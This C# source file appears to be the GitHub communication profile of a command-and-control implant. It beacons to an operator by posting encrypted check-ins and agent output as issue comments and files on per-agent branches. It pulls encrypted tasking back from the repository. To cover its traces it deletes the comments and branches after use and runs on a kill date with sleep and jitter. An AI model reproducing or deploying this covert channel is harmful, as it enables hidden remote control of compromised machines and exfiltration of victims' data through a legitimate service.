using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using Octokit;
using System.Text;
using System.Text.Json;

namespace Agent.Profiles
{
    public class GitHub : IProfile
    {
        public string Name => "github";
        private IAgentConfig agentConfig { get; set; }
        private ICryptoManager crypt { get; set; }
        private IMessageManager messageManager { get; set; }
        private ILogger logger { get; set; }
        private ManualResetEventSlim checkinAvailable = new ManualResetEventSlim(false);
        private AutoResetEvent clientReady = new AutoResetEvent(false);
        private readonly string _uuid = Guid.NewGuid().ToString();
        private CheckinResponse cir;

        private bool checkedin = false;
        private bool connected = false;
        private int currentAttempt = 0;
        private int maxAttempts = 10;

        public bool HasBeaconFailed { get; private set; }
        public event EventHandler<TaskingReceivedArgs> SetTaskingReceived;

        private CancellationTokenSource cancellationTokenSource { get; set; } = new CancellationTokenSource();
        private static readonly GitHubClient client = new GitHubClient(new ProductHeaderValue("ApiClient"));
        private const string DEFAULT_BRANCH_FALLBACK = "main";
        private const string SERVER_FILE_PATH = "server.txt";
        private const string CLIENT_FILE_PATH = "client.txt";
        private readonly IGitHubClient _client;
        private readonly string _owner;
        private readonly string _repo;
        private readonly int _serverIssue;
        private readonly int _clientIssue;
        private readonly int _pollDelayMs;
        private string? _defaultBranch;

        public GitHub(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager)
            : this(config, crypto, logger, messageManager, GitHubProfileConfig.Default)
        {
        }

        internal GitHub(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager, GitHubProfileConfig profileConfig)
        {
            ArgumentNullException.ThrowIfNull(profileConfig);

            this.crypt = crypto;
            this.agentConfig = config;
            this.logger = logger;
            this.messageManager = messageManager;

            if (!string.IsNullOrEmpty(profileConfig.Token))
            {
                client.Credentials = new Credentials(profileConfig.Token);
            }
            this._client = client;
            this._owner = profileConfig.Owner;
            this._repo = profileConfig.Repo;
            this._serverIssue = profileConfig.ServerIssue;
            this._clientIssue = profileConfig.ClientIssue;
            this._pollDelayMs = 3000;
        }

        internal GitHub(IAgentConfig config, ICryptoManager crypto, ILogger logger, IMessageManager messageManager, IGitHubClient gitHubClient, string owner, string repo, int serverIssue, int clientIssue, int pollDelayMs = 3000, int maxAttempts = 10)
        {
            this.crypt = crypto;
            this.agentConfig = config;
            this.logger = logger;
            this.messageManager = messageManager;
            this._client = gitHubClient;
            this._owner = owner;
            this._repo = repo;
            this._serverIssue = serverIssue;
            this._clientIssue = clientIssue;
            this._pollDelayMs = pollDelayMs;
            this.maxAttempts = maxAttempts;
        }

        public async Task<CheckinResponse> Checkin(Checkin checkin)
        {
            this.logger.Debug($"Checkin UUID: {agentConfig.uuid}");

            string msg = JsonSerializer.Serialize(checkin, CheckinJsonContext.Default.Checkin);
            string checkin_msg = this.crypt.Encrypt(msg);
            try
            {
                await _client.Issue.Comment.Create(_owner, _repo, _clientIssue, checkin_msg);
            }
            catch (Exception e)
            {
                this.logger.Debug($"[github] Checkin post error: {e.Message}");
                return new CheckinResponse() { status = "failed" };
            }

            int maxCheckinAttempts = 3;
            int attempt = 0;
            do
            {
                try
                {
                    await Task.Delay(_pollDelayMs, cancellationTokenSource.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }

                List<string> comments = await GetComments();
                if (comments.Count >= 1)
                {
                    try
                    {
                        var parsed = JsonSerializer.Deserialize(comments[0], CheckinResponseJsonContext.Default.CheckinResponse);
                        if (parsed is not null)
                        {
                            this.checkedin = true;
                            this.cir = parsed;
                            return this.cir;
                        }
                    }
                    catch (Exception e)
                    {
                        this.logger.Debug($"[github] Failed to parse checkin response: {e.Message}");
                    }
                }
                attempt++;
            } while (attempt < maxCheckinAttempts);

            return new CheckinResponse()
            {
                status = "failed"
            };
        }

        public async Task StartBeacon()
        {
            this.logger.Debug($"Start beacon UUID: {agentConfig.uuid}");

            this.HasBeaconFailed = false;
            this.currentAttempt = 0;
            this.cancellationTokenSource?.Dispose();
            this.cancellationTokenSource = new CancellationTokenSource();

            while (!cancellationTokenSource.Token.IsCancellationRequested)
            {
                if (this.agentConfig.killDate <= DateTime.Now)
                {
                    this.StopBeacon();
                    break;
                }

                bool branchCreated = false;
                try
                {
                    this.logger.Debug("Creating branch");
                    var baseRef = await GetBaseReferenceAsync();
                    var newBranchRef = new NewReference($"refs/heads/{agentConfig.uuid}", baseRef.Object.Sha);
                    await _client.Git.Reference.Create(_owner, _repo, newBranchRef);
                    branchCreated = true;

                    this.logger.Debug("Checking In");
                    // The pending payload lives on the shared IMessageManager slot so an
                    // unsent payload survives StartBeacon() exiting (maxAttempts or
                    // StopBeacon) and a failover profile can resend it.
                    string payload = messageManager.GetPendingOutboundPayload() ?? messageManager.GetAgentResponseString();
                    messageManager.SetPendingOutboundPayload(payload);
                    string message = this.crypt.Encrypt(payload);
                    string agentSha = await UploadServerPayloadAsync(message);

                    this.logger.Debug("Waiting for response");
                    int maxPollAttempts = 3;
                    int pollAttempt = 0;
                    bool isSuccessful = false;
                    do
                    {
                        await Task.Delay(_pollDelayMs, cancellationTokenSource.Token);
                        try
                        {
                            var branch = await _client.Repository.Branch.Get(_owner, _repo, agentConfig.uuid);
                            if (branch.Commit.Sha != agentSha)
                            {
                                isSuccessful = true;
                            }
                        }
                        catch (NotFoundException)
                        {
                            this.logger.Debug("Response branch not updated yet");
                        }
                        catch (Exception ex)
                        {
                            this.logger.Debug($"[github] Poll error: {ex.Message}");
                        }
                        pollAttempt++;
                    }
                    while (!isSuccessful && pollAttempt < maxPollAttempts);

                    this.logger.Debug("Getting response back");
                    string? encryptedResponse = await ReadClientPayloadAsync(agentConfig.uuid!);
                    if (!string.IsNullOrEmpty(encryptedResponse))
                    {
                        string respPlain = this.crypt.Decrypt(encryptedResponse);
                        if (!string.IsNullOrEmpty(respPlain))
                        {
                            GetTaskingResponse? gtr = JsonSerializer.Deserialize(respPlain, GetTaskingResponseJsonContext.Default.GetTaskingResponse);
                            if (gtr != null)
                            {
                                messageManager.SetPendingOutboundPayload(null);
                                this.currentAttempt = 0;
                                TaskingReceivedArgs tra = new TaskingReceivedArgs(gtr);
                                this.SetTaskingReceived?.Invoke(this, tra);
                            }
                        }
                    }
                }
                catch (OperationCanceledException)
                {
                    break;
                }
                catch (Exception ex)
                {
                    this.logger.Debug($"[github] Beacon error: {ex.Message}");
                    this.currentAttempt++;
                }
                finally
                {
                    if (branchCreated)
                    {
                        try
                        {
                            await _client.Git.Reference.Delete(_owner, _repo, $"heads/{agentConfig.uuid}");
                        }
                        catch (Exception ex)
                        {
                            this.logger.Debug($"[github] Branch delete error: {ex.Message}");
                        }
                    }
                }

                if (this.currentAttempt >= this.maxAttempts)
                {
                    this.HasBeaconFailed = true;
                    this.cancellationTokenSource.Cancel();
                    break;
                }

                try
                {
                    await Task.Delay(Misc.GetSleep(this.agentConfig.sleep, this.agentConfig.jitter) * 1000, cancellationTokenSource.Token);
                }
                catch (OperationCanceledException)
                {
                    break;
                }
            }
        }

        public bool StopBeacon()
        {
            this.cancellationTokenSource.Cancel();
            return true;
        }

        private async Task<Reference> GetBaseReferenceAsync()
        {
            string branch = await ResolveDefaultBranchAsync();
            try
            {
                return await _client.Git.Reference.Get(_owner, _repo, $"heads/{branch}");
            }
            catch (NotFoundException)
            {
                _defaultBranch = null;
                throw;
            }
        }

        private async Task<string> ResolveDefaultBranchAsync()
        {
            if (!string.IsNullOrEmpty(_defaultBranch))
            {
                return _defaultBranch;
            }

            Repository repository = await _client.Repository.Get(_owner, _repo);
            _defaultBranch = string.IsNullOrEmpty(repository?.DefaultBranch)
                ? DEFAULT_BRANCH_FALLBACK
                : repository.DefaultBranch;
            return _defaultBranch;
        }

        private async Task<string> UploadServerPayloadAsync(string message)
        {
            var createRequest = new CreateFileRequest(agentConfig.uuid, message, agentConfig.uuid);
            try
            {
                var createResult = await _client.Repository.Content.CreateFile(_owner, _repo, SERVER_FILE_PATH, createRequest);
                return createResult.Commit.Sha;
            }
            catch (ApiValidationException)
            {
                RepositoryContent? existing = await GetFileEntryAsync(SERVER_FILE_PATH, agentConfig.uuid!);
                if (string.IsNullOrEmpty(existing?.Sha))
                {
                    throw;
                }

                var updateRequest = new UpdateFileRequest(agentConfig.uuid, message, existing.Sha, agentConfig.uuid);
                var updateResult = await _client.Repository.Content.UpdateFile(_owner, _repo, SERVER_FILE_PATH, updateRequest);
                return updateResult.Commit.Sha;
            }
        }

        private async Task<string?> ReadClientPayloadAsync(string branch)
        {
            RepositoryContent? file = await GetFileEntryAsync(CLIENT_FILE_PATH, branch);
            if (file is null)
            {
                return null;
            }

            if (!string.IsNullOrEmpty(file.Content))
            {
                return file.Content;
            }

            if (string.IsNullOrEmpty(file.Sha))
            {
                return null;
            }

            if (!string.Equals(file.Encoding, "none", StringComparison.OrdinalIgnoreCase) && file.Size <= 0)
            {
                return null;
            }

            Blob blob = await _client.Git.Blob.Get(_owner, _repo, file.Sha);
            return DecodeBlobContent(blob);
        }

        private async Task<RepositoryContent?> GetFileEntryAsync(string path, string branch)
        {
            try
            {
                var fileContents = await _client.Repository.Content.GetAllContentsByRef(_owner, _repo, path, branch);
                return fileContents is not null && fileContents.Count > 0 ? fileContents[0] : null;
            }
            catch (ForbiddenException)
            {
                var rootContents = await _client.Repository.Content.GetAllContentsByRef(_owner, _repo, branch);
                return rootContents?.FirstOrDefault(c =>
                    string.Equals(c.Path, path, StringComparison.Ordinal) ||
                    string.Equals(c.Name, path, StringComparison.Ordinal));
            }
        }

        private static string? DecodeBlobContent(Blob? blob)
        {
            if (string.IsNullOrEmpty(blob?.Content))
            {
                return null;
            }

            if (blob.Encoding == EncodingType.Base64)
            {
                return Encoding.UTF8.GetString(Convert.FromBase64String(blob.Content));
            }

            return blob.Content;
        }

        internal async Task<List<string>> GetComments()
        {
            var comments = new List<string>();

            try
            {
                var all_comments = await _client.Issue.Comment.GetAllForIssue(_owner, _repo, _serverIssue);
                foreach (var comment in all_comments)
                {
                    if (string.IsNullOrEmpty(comment?.Body))
                    {
                        continue;
                    }

                    try
                    {
                        byte[] rawBytes = Convert.FromBase64String(comment.Body);
                        string msg = Encoding.UTF8.GetString(rawBytes);
                        if (msg.Length < 36)
                        {
                            continue;
                        }

                        string payloadUuid = msg.Substring(0, 36);
                        if (payloadUuid == agentConfig.uuid)
                        {
                            string decrypted = this.crypt.Decrypt(comment.Body);
                            if (!string.IsNullOrEmpty(decrypted))
                            {
                                comments.Add(decrypted);
                            }

                            try
                            {
                                await _client.Issue.Comment.Delete(_owner, _repo, comment.Id);
                            }
                            catch (Exception e)
                            {
                                this.logger.Debug($"[github] Comment delete error: {e.Message}");
                            }
                        }
                    }
                    catch (FormatException)
                    {
                        // Ignore non-Base64 comments
                    }
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"[github] GetComments error: {e.Message}");
            }
            return comments;
        }
    }
}